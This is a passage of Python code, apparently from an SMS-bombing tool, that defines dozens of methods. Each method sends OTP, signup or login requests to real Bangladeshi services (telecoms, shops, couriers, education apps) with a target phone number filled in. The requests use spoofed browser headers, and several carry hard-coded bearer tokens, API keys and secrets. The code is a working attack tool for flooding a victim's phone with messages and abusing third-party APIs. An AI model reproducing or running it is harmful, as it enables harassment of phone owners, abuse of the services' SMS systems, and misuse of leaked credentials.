            body_type='JSON',
            body_data={'email': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_19(self):
        url = "https://api.shikho.com/auth/v2/send/sms"
        return await self._execute_dex_api(
            'API19 - Shikho SMS',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://shikho.com', 'pragma': 'no-cache', 'referer': 'https://shikho.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}","type":"student","auth_type":"signup","vendor":"shikho"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_20(self):
        url = "https://reseller.circle.com.bd/api/v2/auth/signup"
        return await self._execute_dex_api(
            'API20 - Circle Signup',
            url,
            method='POST',
            headers={'User-Agent': 'Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 6.0; Trident/4.0)', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"{phone}","email_or_phone":"{phone}","password":"123456","password_confirmation":"123456","register_by":"phone"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_21(self):
        url = "https://api.bdtickets.com:20100/v1/auth"
        return await self._execute_dex_api(
            'API21 - BDTickets Auth',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://bdtickets.com', 'pragma': 'no-cache', 'priority': 'u=1, i', 'referer': 'https://bdtickets.com/', 'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-site', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data={'createUserCheck': True, 'phoneNumber': '{phone}', 'applicationChannel': 'WEB_APP'},
            body_json=None,
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_22(self):
        url = "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp"
        return await self._execute_dex_api(
            'API22 - Grameenphone OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Linux; Android 8.0.0; SM-G960F Build/R16NW) AppleWebKit/537.36'},
            body_type='JSON',
            body_data={'phone': '{phone}', 'email': '', 'language': 'en'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_23(self):
        url = "https://rflbestbuy.com/api/login/?lang_code=en&currency_code=BDT"
        return await self._execute_dex_api(
            'API23 - RFL BestBuy Login',
            url,
            method='POST',
            headers={'Host': 'rflbestbuy.com', 'Authorization': 'Bearer bWlzNTdAcHJhbmdyb3VwLmNvbTpJWE94N1NVUFYwYUE0Rjg4Nmg4bno5V2I2STUzNTNBQQ==', 'Content-Type': 'application/json', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.2.2'},
            body_type='JSON',
            body_data={'company_id': '26', 'password2': 'Riyaz@123', 'currency_code': 'BDT', 'user_type': 'C', 'email': '{phone}@gmail.com', 'g_id': '', 'lang_code': 'en', 'operating_system': 'Android', 'otp_verify': False, 'password1': 'Riyaz@123', 'phone': '{phone}', 'storefront_id': '3'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_24(self):
        url = "https://api-dynamic.chorki.com/v1/auth/login?country=BD&platform=mobile"
        return await self._execute_dex_api(
            'API24 - Chorki Login',
            url,
            method='POST',
            headers={'User-Agent': 'Chorki/2.0.33 (Android 13; GM1917; GM1917; arm64-v8a)', 'Accept': 'application/json', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'number': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_25(self):
        url = "https://api.hishabexpress.com/login/status"
        return await self._execute_dex_api(
            'API25 - Hishab Express Login',
            url,
            method='POST',
            headers={'user-agent': 'Dart/2.19 (dart:io)', 'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'msisdn': '{phone}', 'hash': 'Hello'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_26(self):
        url = "https://mujib.chorcha.net/auth/check?phone={phone}"
        return await self._execute_dex_api(
            'API26 - Chorcha Auth Check',
            url,
            method='GET',
            headers={'accept': '*/*', 'x-chorcha-mode': 'prod', 'x-chorcha-platform': 'web'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_27(self):
        url = "https://m-backend.wafilife.com/wp-json/wc/v2/send-otp?p={phone}&consumer_key=ck_e8c5b4a69729dd913dce8be03d7878531f6511ff&consumer_secret=cs_f866e5c6543065daa272504c2eea71044579cff3"
        return await self._execute_dex_api(
            'API27 - Wafilife OTP',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_28(self):
        url = "https://api.chardike.com/api/chardike-login-need"
        return await self._execute_dex_api(
            'API29 - Chardike OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '{phone}', 'otp_type': 'login', 'from_request': 'WEB'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_29(self):
        url = "https://dev.etestpaper.net/api/v4/auth/otp"
        return await self._execute_dex_api(
            'API30 - E-TestPaper OTP',
            url,
            method='POST',
            headers={'content-type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '{phone}', 'recaptcha': '668be73dcad2999a957ff440'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_30(self):
        url = "https://gpayapp.grameenphone.com/prod_mfs/sub/user/checksignup"
        return await self._execute_dex_api(
            'API31 - GPay Signup',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'deviceId': '35{phone}30', 'msisdn': '{phone}', 'tran_type': 'OTPREQSIGNUP'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_31(self):
        url = "https://apps.applink.com.bd/appstore-v4-server/login/otp/request"
        return await self._execute_dex_api(
            'API32 - Applink OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'msisdn': '{phone}'},
            body_json=None,
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_32(self):
        url = "https://app.priyoshikkhaloy.com/api/user/register-login.php"
        return await self._execute_dex_api(
            'API33 - Priyoshikkhaloy',
            url,
            method='POST',
            headers={'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'mobile': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_33(self):
        url = "https://api.kabbik.com/v1/auth/otpnew"
        return await self._execute_dex_api(
            'API34 - Kabbik OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoiMjgyMCIsInJvbGUiOjEsImlhdCI6MTY2NTc0NjIyNX0.dSY47sipaGTI_OtsysFWw_kaKZKWHWRtp4vklstVgVc'},
            body_type='JSON',
            body_data=None,
            body_json='{"msisdn":"{phone}","currentTimeLong":{timestamp},"passKey":"qOQNBtVmoTTPVmfn"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_34(self):
        url = "https://salextra.com.bd/customer/checkusernameavailabilityonregistration"
        return await self._execute_dex_api(
            'API35 - Salextra',
            url,
            method='POST',
            headers={'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'username': '{phone}', 'loginType': 'MOBILE'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_35(self):
        url = "https://api.sundora.com.bd/api/user/customer/"
        return await self._execute_dex_api(
            'API36 - Sundora',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"customer":{"email":"user{phone}@gmail.com","password":"#bUV?\'3*N#7N}.g","password_confirmation":"#bUV?\'3*N#7N}.g","phone":"+880{phone}","draft_order_id":null,"first_name":"User","last_name":"Test","note":{"birthday":"","gender":"male"},"withTimeout":true,"newsletter_email":true,"newsletter_sms":true}}',
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_36(self):
        url = "https://api.mygp.cinematic.mobi/api/v1/otp/88{phone}/SBENT_3GB7D"
        return await self._execute_dex_api(
            'API37 - MyGP Cinematic',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"accessinfo":{"access_token":"K165S6V6q4C6G7H0y9C4f5W7t5YeC6","referenceCode":"20190827042622"}}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_37(self):
        url = "https://bajistar.com:1443/public/api/v1/getOtp?recipient=88{phone}"
        return await self._execute_dex_api(
            'API38 - Bajistar',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_38(self):
        url = "https://api.doctime.com.bd/api/authenticate"
        return await self._execute_dex_api(
            'API39 - Doctime',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'contact_no': '{phone}', 'country_calling_code': '88'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_39(self):
        url = "https://webloginda.grameenphone.com/backend/api/v1/otp"
        return await self._execute_dex_api(
            'API40 - Grameenphone FI',
            url,
            method='POST',
            headers={'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'msisdn': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_40(self):
        url = "https://meenabazardev.com/api/mobile/front/send/otp?CellPhone={phone}&type=login"
        return await self._execute_dex_api(
            'API41 - Meenabazar',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_41(self):
        url = "https://api.medeasy.health/api/send-otp/{phone}/"
        return await self._execute_dex_api(
            'API42 - Medeasy',
            url,
            method='GET',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'origin': 'https://medeasy.health', 'pragma': 'no-cache', 'referer': 'https://medeasy.health/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_42(self):
        url = "http://apibeta.iqra-live.com/api/v1/sent-otp/{phone}"
        return await self._execute_dex_api(
            'API43 - Iqra Live',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_43(self):
        url = "https://chokrojan.com/api/v1/passenger/login/mobile"
        return await self._execute_dex_api(
            'API44 - Chokrojan',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'mobile_number': '{phone}', 'otp_token': '826cb796fd3f163c420c8da1238aa9d1c4da36d4f5729d711a9cacaca47df5a7'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_44(self):
        url = "https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0"
        return await self._execute_dex_api(
            'API45 - Shomvob',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY2MzMzMDkzMn0.4Wa_u0ZL_6I37dYpwVfiJUkjM97V3_INKVzGYlZds1s'},
            body_type='JSON',
            body_data={'phone': '88{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_45(self):
        url = "https://api.redx.com.bd/v1/user/signup"
        return await self._execute_dex_api(
            'API46 - RedX Signup 2',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'name': 'User', 'phoneNumber': '{phone}', 'service': 'redx'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_46(self):
        url = "https://mybdjobsorchestrator-odcx6humqq-as.a.run.app/api/CreateAccountOrchestrator/CreateAccount"
        return await self._execute_dex_api(
            'API48 - BDJobs',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"firstName":"User","lastName":"","gender":"M","email":"user{phone}@gmail.com","userName":"{phone}","password":"Password@123","confirmPassword":"Password@123","mobile":"{phone}","countryCode":"88"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_47(self):
        url = "https://ultimateasiteapi.com/api/register-customer"
        return await self._execute_dex_api(
            'API49 - Ultimate Organic Register',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'customer_name': 'User', 'customer_password': '12345678', 'customer_password_confirmation': '12345678', 'customer_email': '{phone}@gmail.com', 'customer_contact': '{phone}', 'customer_dob': '2000-01-01', 'customer_gender': 'male'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_48(self):
        url = "https://ultimateasiteapi.com/api/forget-customer-password"
        return await self._execute_dex_api(
            'API50 - Ultimate Organic Forget',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'user_input': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_49(self):
        url = "https://foodaholic.com.bd/api/v1/auth/login-otp"
        return await self._execute_dex_api(
            'API51 - Foodaholic',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '{phone}'},
            body_json=None,
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_50(self):
        url = "https://api.kfcbd.com/register"
        return await self._execute_dex_api(
            'API52 - KFC BD',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"User","email":"user{phone}@gmail.com","mobile":"{phone}","device_token":"test","otp":null}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_51(self):
        url = "https://bkwebsitethc.grameenphone.com/api/v1/offer/send_otp"
        return await self._execute_dex_api(
            'API53 - GP Offer OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'msisdn': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_52(self):
        url = "https://app.eonbazar.com/api/auth/register"
        return await self._execute_dex_api(
            'API54 - Eonbazar Register',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile":"{phone}","name":"User Test","password":"Password123","email":"user{phone}@gmail.com"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_53(self):
        url = "https://api.eat-z.com/auth/customer/app-connect"
        return await self._execute_dex_api(
            'API55 - Eat-Z',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'username': '+880{phone}'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_54(self):
        url = "https://api.osudpotro.com/api/v1/users/send_otp"
        return await self._execute_dex_api(
            'API56 - Osudpotro',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json;charset=UTF-8', 'origin': 'https://osudpotro.com', 'pragma': 'no-cache', 'referer': 'https://osudpotro.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile":"+88-{phone}","deviceToken":"web","language":"en","os":"web"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_55(self):
        url = "https://api.kormi24.com/graphql"
        return await self._execute_dex_api(
            'API57 - Kormi24',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"operationName":"sendOTP","variables":{"type":1,"mobile":"{phone}","hash":"c3275518789fb74ac6cc30ce030afbf0bdff578579e2fb64571e63f5b2680180"},"query":"mutation sendOTP($mobile: String!, $type: Int!, $additional: String, $hash: String!) { sendOTP(mobile: $mobile, type: $type, additional: $additional, hash: $hash) { status message __typename } }"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_56(self):
        url = "https://weblogin.grameenphone.com/backend/api/v1/otp"
        return await self._execute_dex_api(
            'API58 - Weblogin GP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'msisdn': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_57(self):
        url = "https://www.shwapno.com/api/auth"
        return await self._execute_dex_api(
            'API59 - Shwapno',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://www.shwapno.com', 'pragma': 'no-cache', 'referer': 'https://www.shwapno.com/', 'traceparent': '00-950b6255260db5b78144a5364da6244e-fb81f0ea4854a63a-00', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phoneNumber":"{phone}"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_58(self):
        url = "https://developer.quizgiri.xyz:443/api/v2.0/send-otp"
        return await self._execute_dex_api(
            'API60 - Quizgiri',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '{phone}', 'country_code': '+880'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_59(self):
        url = "https://myblapi.banglalink.net/api/v1/send-otp"
        return await self._execute_dex_api(
            'API61 - Banglalink MyBL',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phone': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_60(self):
        url = "https://api.waltonplaza.com.bd/graphql"
        return await self._execute_dex_api(
            'API62 - Walton Plaza',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"operationName":"createCustomerOtp","variables":{"auth":{"countryCode":"880","deviceUuid":"test-device","phone":"{phone}"},"device":null},"query":"mutation createCustomerOtp($auth: CustomerAuthInput!, $device: DeviceInput) { createCustomerOtp(auth: $auth, device: $device) { message result { id __typename } statusCode __typename } }"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_61(self):
        url = "https://apialpha.pbs.com.bd/api/OTP/generateOTP"
        return await self._execute_dex_api(
            'API63 - PBS',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://pbs.com.bd', 'pragma': 'no-cache', 'referer': 'https://pbs.com.bd/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-secure-authtag': '4CKovvGE+xWQgIuI4bLwMw==', 'x-secure-encryptedtext': 'y1L3kLfCrGnoeSZnFet6g81Q0czW+Sdu', 'x-secure-iv': 'Ywkd8Qqo3YVnQkDu'},
            body_type='JSON',
            body_data=None,
            body_json='{"userPhone":"{phone}","otp":"","oTPType":"Login with OTP","DiviceId":"08796c97-b112-495d-ac49-9348d0798980"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_62(self):
        url = "https://mcprod.aarong.com/graphql"
        return await self._execute_dex_api(
            'API64 - Aarong',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://www.aarong.com', 'pragma': 'no-cache', 'referer': 'https://www.aarong.com/', 'store': 'default', 'token': 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjE3ODM4NTA1MTcsImV4cCI6MTc4Mzg1MDUzMn0.lgdX_wUkrHHNyWQqFb3EfmqywgBR_8u80X9pVaXPDVw', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"query":"\\\\n          mutation createCustomerV2($firstname: String\\u0021, $lastname: String\\u0021, $mobile_number:String\\u0021, $email: String\\u0021, $dob: String\\u0021, $gender: Int\\u0021, $password: String\\u0021, $registered_from: String\\u0021) {\\\\n            createCustomerV2(\\\\n              input: {\\\\n                firstname: $firstname\\\\n                lastname: $lastname\\\\n                mobile_number: $mobile_number\\\\n                email: $email\\\\n                dob: $dob\\\\n                gender: $gender\\\\n                password: $password\\\\n                registered_from: $registered_from\\\\n              }\\\\n            ) {\\\\n              customer {\\\\n                firstname\\\\n                lastname\\\\n                email\\\\n                mobile_number\\\\n              }\\\\n            }\\\\n          }\\\\n        ","variables":{"firstname":"{randomName}","lastname":"{randomName}","mobile_number":"{phone}","email":"{randomName}12@gmail.com","dob":"20-07-1973","gender":"1","password":"Rakib123456","registered_from":"Web"}}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_63(self):
        url = "https://api.arogga.com/auth/v1/sms/send?f=app&v=6.2.7&os=android&osv=33"
        return await self._execute_dex_api(
            'API65 - Arogga App',
            url,
            method='POST',
            headers={'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'mobile': '{phone}', 'fcmToken': '', 'referral': ''},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_64(self):
        url = "https://api-gateway.sundarbancourierltd.com/graphql"
        return await self._execute_dex_api(
            'API149 - Sundarban Courier GraphQL (curl txt dup)',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'Host': 'api-gateway.sundarbancourierltd.com', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0)', 'Accept-Language': 'en-US,en;q=0.5', 'Referer': 'https://customer.sundarbancourierltd.com/', 'Origin': 'https://customer.sundarbancourierltd.com'},
            body_type='JSON',
            body_data=None,
            body_json='{"operationName":"CreateAccessToken","variables":{"accessTokenFilter":{"userName":"{phone}"}},"query":"mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) { createAccessToken(accessTokenFilter: $accessTokenFilter) { message statusCode result { phone otpCounter __typename } __typename } }"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_65(self):
        url = "https://developer.quiztime.gamehubbd.com/api/v2.0/send-otp"
        return await self._execute_dex_api(
            'API67 - QuizTime',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'country_code': '+88', 'phone': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_66(self):
        url = "https://dressup.com.bd/wp-json/api/flutter_user/digits/send_otp"
        return await self._execute_dex_api(
            'API68 - DressUp',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'country_code': '+880', 'mobile': '{phone}', 'type': 'login', 'whatsapp': False},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_67(self):
        url = "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web"
        return await self._execute_dex_api(
            'API69 - Ghoori Learning',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'mobile_no': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_68(self):
        url = "https://api.garibookadmin.com/api/v3/user/login"
        return await self._execute_dex_api(
            'API70 - Garibook',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'mobile': '{phone}', 'recaptcha_token': 'garibookcaptcha', 'channel': 'web'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_69(self):
        url = "https://fabrilifess.com/api/wp-json/wc/v2/user/register"
        return await self._execute_dex_api(
            'API71 - Fabrilife Signup',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'name': 'User Test', 'email': '{phone}@gmail.com', 'phone': '{phone}', 'password': 'Password@123'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_70(self):
        url = "https://fabrilifess.com/api/wp-json/wc/v2/user/phone-login/{phone}"
        return await self._execute_dex_api(
            'API72 - Fabrilife OTP',
            url,
            method='POST',
            headers={'otpkey': 'uzmgAMHfQrukDqV1ecZ2xJGwqjiVPnE0byuqw2MW'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_71(self):
        url = "https://bdia.btcl.com.bd/client/client/registrationMobVerification-2.jsp?moduleID=1"
        return await self._execute_dex_api(
            'API73 - BTCL BDIA',
            url,
            method='POST',
            headers={'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://bdia.btcl.com.bd', 'pragma': 'no-cache', 'referer': 'https://bdia.btcl.com.bd/client/client/registrationMobVerification-1.jsp?moduleID=1', 'sec-fetch-user': '?1', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='FORM_DATA',
            body_data={'actionType': 'otpSend', 'mobileNo': '{phone}'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_72(self):
        url = "https://phonebill.btcl.com.bd/api/ecare/anonym/sendOTP.json"
        return await self._execute_dex_api(
            'API74 - BTCL PhoneBill Register',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phoneNbr': '{phone}', 'email': '', 'OTPType': 1, 'userName': ''},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_73(self):
        url = "https://phonebill.btcl.com.bd/api/ecare/anonym/sendOTP.json"
        return await self._execute_dex_api(
            'API75 - BTCL PhoneBill Login',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'OTPType': 15, 'userName': '{phone}', 'isNewPhoneOrEmail': False},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_74(self):
        url = "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp"
        return await self._execute_dex_api(
            'API76 - RedX Merchant OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://redx.com.bd', 'pragma': 'no-cache', 'referer': 'https://redx.com.bd/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phoneNumber":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_75(self):
        url = "https://www.khaasfood.com/wp-admin/admin-ajax.php"
        return await self._execute_dex_api(
            'API77 - KhaasFood Digits OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/javascript, */*; q=0.01', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'x-requested-with': 'XMLHttpRequest'},
            body_type='FORM_DATA',
